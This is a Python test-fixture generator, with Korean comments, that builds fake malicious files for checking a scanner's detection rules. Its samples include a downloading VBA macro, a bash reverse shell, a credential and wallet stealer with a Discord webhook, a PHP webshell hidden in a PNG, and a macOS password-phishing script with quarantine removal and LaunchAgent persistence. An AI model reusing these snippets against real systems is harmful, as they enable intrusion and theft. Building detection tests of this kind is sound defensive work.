"""테스트용 가짜 위협 파일 생성기.

실제로 동작하는 악성 코드는 없고, 탐지 규칙에 걸리는 "모양"만 흉내 낸 무해한 텍스트/구조입니다.
저장소에 위험 문자열이 그대로 남지 않도록 테스트 실행 시 임시 폴더에 만들어 쓰고 지웁니다.
"""
from __future__ import annotations

import io
import os
import shutil
import struct
import subprocess
import tarfile
import zipfile
import zlib

J = "".join  # 위험 문자열을 조각으로 나눠 두었다가 합친다 (백신 오탐 방지)
HOST = "update.example.invalid"


def _w(root, name, data):
    p = os.path.join(root, name)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(data if isinstance(data, bytes) else data.encode())
    return p


def _vba_compress_literal(src: bytes) -> bytes:
    body = bytearray()
    for i in range(0, len(src), 8):
        body.append(0)
        body += src[i:i + 8]
    header = ((len(body) + 2 - 3) & 0xFFF) | (0b011 << 12) | 0x8000
    return b"\x01" + struct.pack("<H", header) + bytes(body)


def _cfb(storage: str, name: str, data: bytes) -> bytes:
    SECT, ENDC, FREE, FATS, NOS = 512, 0xFFFFFFFE, 0xFFFFFFFF, 0xFFFFFFFD, 0xFFFFFFFF
    n = (len(data) + SECT - 1) // SECT
    fat = [FATS, ENDC] + [3 + i if i < n - 1 else ENDC for i in range(n)]
    fat += [FREE] * (128 - len(fat))

    def ent(nm, typ, child=NOS, start=0, size=0):
        nb = nm.encode("utf-16-le") + b"\0\0"
        e = nb + b"\0" * (64 - len(nb)) + struct.pack("<HBB", len(nb), typ, 1) + struct.pack("<III", NOS, NOS, child)
        return e + b"\0" * 36 + struct.pack("<III", start, size, 0)

    d = ent("Root Entry", 5, child=1, start=ENDC) + ent(storage, 1, child=2) + ent(name, 2, start=2, size=len(data))
    d += b"\0" * (SECT - len(d))
    hdr = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1" + b"\0" * 16 + struct.pack("<HHHHH", 0x3E, 3, 0xFFFE, 9, 6) + b"\0" * 6
    hdr += struct.pack("<IIIIIIIII", 0, 1, 1, 0, 4096, ENDC, 0, ENDC, 0) + struct.pack("<I", 0) + struct.pack("<I", FREE) * 108
    return hdr + struct.pack("<128I", *fat) + d + data + b"\0" * (n * SECT - len(data))


def make_malicious(root: str) -> dict[str, list[str]]:
    """만든 파일 경로 → 반드시 탐지되어야 하는 규칙 ID 목록."""
    exp: dict[str, list[str]] = {}

    vba = J(["Attribute VB_Name = \"ThisDocument\"\r\nSub Auto", "Open()\r\n  Set x = CreateObject(\"MSXML2.XML", "HTTP\")\r\n",
             f"  x.Open \"GET\", \"http://{HOST}/p.exe\", False\r\n  Sh", "ell \"cmd /c start %TEMP%\\p.exe\", vbHide\r\nEnd Sub\r\n"]).encode()
    p = _w(root, "office/invoice_macro.doc", _cfb("VBA", "ThisDocument", b"\0" * 4096 + _vba_compress_literal(vba)))
    exp[p] = ["VBA-AUTO-DOWNLOAD-EXEC", "VBA-SHELL", "VBA-DOWNLOAD"]

    js = J(["var s = unescape('%u9090'); util.pr", "intf('%45000f', 1.0);"]).encode()
    c = zlib.compress(js)
    pdf = (b"%PDF-1.4\n1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >> endobj\n2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj\n"
           b"3 0 obj << /Type /Page /Parent 2 0 R >> endobj\n4 0 obj << /S /J#61vaScript /JS 5 0 R >> endobj\n"
           + b"5 0 obj << /Length %d /Filter /FlateDecode >> stream\n" % len(c) + c + b"\nendstream endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n")
    exp[_w(root, "docs/statement.pdf", pdf)] = ["PDF-AUTO-JS", "PDF-OBFUSCATED-NAMES", "EXPLOIT-PDF-JS"]

    ole1 = struct.pack("<III", 0x0501, 2, 11) + b"Equation.3\0" + b"\0" * 8 + struct.pack("<I", 64) + b"\0" * 64
    exp[_w(root, "docs/report.rtf", b"{\\rtf1{\\object\\objemb\\objupdate{\\*\\objdata " + ole1.hex().encode() + b"}}}")] = ["RTF-EQUATION", "RTF-OBJUPDATE"]

    bio = io.BytesIO()
    with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/document.xml", "<w:document/>")
        z.writestr("word/_rels/settings.xml.rels", f'<Relationships><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://{HOST}/t.dotm" TargetMode="External"/></Relationships>')
    exp[_w(root, "office/contract.docx", bio.getvalue())] = ["OOXML-REMOTE-TEMPLATE"]

    revsh = J(["#!/bin/bash\nbash -i >& /dev/", "tcp/203.0.113.7/4444 0>&1\n"]).encode()
    tb = io.BytesIO()
    with tarfile.open(fileobj=tb, mode="w:gz") as t:
        ti = tarfile.TarInfo("pkg/bin/helper.sh")
        ti.size = len(revsh)
        t.addfile(ti, io.BytesIO(revsh))
    exp[_w(root, "archives/pkg-1.0.tar.gz", tb.getvalue())] = ["RS-BASH-DEVTCP"]

    stealer = J(["import os, base64, zlib\n", "p = 'Google\\\\Chrome\\\\User Data\\\\Local State'\n",
                 "t = ['Login Data', 'Telegram Desktop\\\\tdata', 'wallet.dat', 'nkbihfbeogaeaoehlefnkodbefgpgknn']\n",
                 "ex", "ec(zlib.decompress(base64.b64decode('eJzLSM3JyQcABiwCFQ==')))\n",
                 "hook = 'https://discord.com/api/web", "hooks/123456789012345678/abcdefghijklmnopqrstuvwxyzABCDEFGH'\n"]).encode()
    inner = io.BytesIO()
    with zipfile.ZipFile(inner, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("steal/run.py", stealer)
    outer = io.BytesIO()
    with zipfile.ZipFile(outer, "w", zipfile.ZIP_DEFLATED) as z:
        z.writestr("inner.zip", inner.getvalue())
    exp[_w(root, "archives/nested.zip", outer.getvalue())] = ["OBF-PY-EXEC-DECODE", "STEAL-MULTI", "STEAL-CRYPTO-WALLET", "EXFIL-DISCORD-WEBHOOK"]

    exp[_w(root, "web/logo.png", b"\x89PNG\r\n\x1a\n" + b"\0" * 64 + J(["<?php sys", "tem($_GET['c']); ?>"]).encode())] = ["IMG-EMBEDDED-CODE"]
    exp[_w(root, "src/auth.js", "const isAdmin = false;\n/*‮ } ⁦if (isAdmin)⁩ */\n")] = ["HIDDEN-BIDI"]
    exp[_w(root, "eicar.com", J(["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-", "ANTIVIRUS-TEST-FILE!$H+H*"]))] = ["TEST-EICAR"]

    # macOS 계열: 가짜 비밀번호 창 + LaunchAgent 지속성 + 격리 해제 (AMOS 스틸러 흉내)
    mac = J(["#!/bin/zsh\nosascript -e 'display dialog \"macOS needs your password\" default answer \"\" with hid", "den answer'\n",
             "xattr -d com.apple.quar", "antine /tmp/.helper\n", f"cu", f"rl -s http://{HOST}/a -o /tmp/.helper\n",
             "cp x.plist ~/Library/LaunchAgents/com.apple.update.plist\nlaunchctl load ~/Library/LaunchAgents/com.apple.update.plist\n"])
    sh = _w(root, "mac/installer.command", mac)
    exp[sh] = ["STEAL-MAC-PASSWORD-PHISH", "PERSIST-MAC-LAUNCH", "EVADE-MAC-QUARANTINE"]

    # bsdtar 로 만드는 7z / ISO / XAR(pkg) / CPIO — 로컬 버전 전용 형식
    bsdtar = shutil.which("bsdtar")
    if bsdtar:
        stage = os.path.join(root, "_stage")
        os.makedirs(stage, exist_ok=True)
        shutil.copy(sh, os.path.join(stage, "postinstall"))
        for fmt, name in (("7zip", "archives/tools.7z"), ("iso9660", "archives/disk.iso"), ("xar", "archives/Setup.pkg"), ("cpio", "archives/payload.cpio")):
            out = os.path.join(root, name)
            r = subprocess.run([bsdtar, "--format", fmt, "-cf", out, "-C", stage, "postinstall"], capture_output=True)
            if r.returncode == 0:
                exp[out] = ["STEAL-MAC-PASSWORD-PHISH"]
        hdiutil = shutil.which("hdiutil")
        if hdiutil:
            out = os.path.join(root, "archives/Installer.dmg")
            r = subprocess.run([hdiutil, "create", "-quiet", "-srcfolder", stage, "-format", "UDZO", "-volname", "Installer", out], capture_output=True)
            if r.returncode == 0:
                exp[out] = ["STEAL-MAC-PASSWORD-PHISH"]
        shutil.rmtree(stage, ignore_errors=True)
    return exp


def make_benign(root: str) -> list[str]:
    files = [
        _w(root, "app.py", "import json\n\ndef main():\n    print(json.dumps({'ok': True}))\n\nif __name__ == '__main__':\n    main()\n"),
        _w(root, "data.json", '{"name": "demo", "items": [1, 2, 3]}'),
        _w(root, "README.md", "# 프로젝트\n\n설치: `pip install -r requirements.txt`\n"),
    ]
    for src in ("/bin/ls", "/usr/bin/true"):
        if os.path.exists(src):
            dst = os.path.join(root, os.path.basename(src))
            shutil.copy(src, dst)
            files.append(dst)
    return files
